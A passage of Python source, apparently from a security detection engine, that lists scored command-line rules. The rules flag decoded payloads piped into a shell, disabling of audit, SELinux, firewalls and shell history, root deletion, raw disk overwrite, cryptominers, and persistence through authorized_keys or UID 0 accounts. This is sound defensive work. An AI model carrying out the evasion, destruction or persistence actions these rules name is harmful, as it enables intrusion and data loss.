        "staged_execution",
        lambda command: _pipeline(command, False),
    ),
    _CommandRule(
        "DECODE_PIPE_SHELL_V1",
        "Base64 decode piped into shell",
        70,
        "high",
        "encoded_execution",
        lambda command: _pipeline(command, True),
    ),
    _CommandRule(
        "SHELL_HISTORY_DISABLE_V1",
        "Shell history disabling",
        35,
        "medium",
        "defense_evasion",
        _history,
    ),
    _CommandRule(
        "AUDIT_DISABLE_V1", "Audit disable option", 85, "critical", "defense_evasion", _audit
    ),
    _CommandRule(
        "SECURITY_TOOL_TAMPER_V1",
        "Disabling or clearing security monitoring (agent/auditd/logs)",
        80,
        "critical",
        "defense_evasion",
        _security_tamper,
    ),
    _CommandRule(
        "SETUID_SHELL_V1",
        "Setuid enabled on shell executable path",
        80,
        "critical",
        "privilege_configuration",
        _setuid,
    ),
    _CommandRule(
        "RAW_DEVICE_OVERWRITE_V1",
        "Raw disk overwrite from zero or random device",
        100,
        "critical",
        "destructive_command",
        _overwrite,
    ),
    _CommandRule(
        "RECURSIVE_ROOT_DELETE_V1",
        "Forced recursive root deletion with root protection disabled",
        100,
        "critical",
        "destructive_command",
        _root_delete,
    ),
    _CommandRule(
        "STRATUM_MINER_V1",
        "Miner with explicit stratum pool and user",
        60,
        "high",
        "resource_abuse",
        _miner,
    ),
    _CommandRule(
        "SELINUX_ENFORCE_DISABLE_V1",
        "SELinux switched to permissive mode",
        85,
        "critical",
        "defense_evasion",
        _selinux_disable,
    ),
    _CommandRule(
        "FIREWALL_DISABLE_V1",
        "Host firewall disabled or default-accept policy set",
        60,
        "high",
        "defense_evasion",
        _firewall_disable,
    ),
    _CommandRule(
        "FILE_IMMUTABLE_SET_V1",
        "Immutable attribute set on a file path",
        50,
        "medium",
        "persistence",
        _immutable_set,
    ),
    _CommandRule(
        "SSH_AUTHORIZED_KEYS_WRITE_V1",
        "Write into an SSH authorized_keys path",
        85,
        "critical",
        "persistence",
        _authorized_key_write,
    ),
    _CommandRule(
        "ROOT_USER_ADD_V1",
        "Account created or changed with duplicate UID 0",
        85,
        "critical",
        "privilege_configuration",
        _root_user_add,
    ),
)

BEHAVIOR_DIMENSIONS = {rule.rule_id: rule.dimension for rule in _RULES}


def command_line_rules() -> tuple[DetectionRule, ...]:
    return _RULES
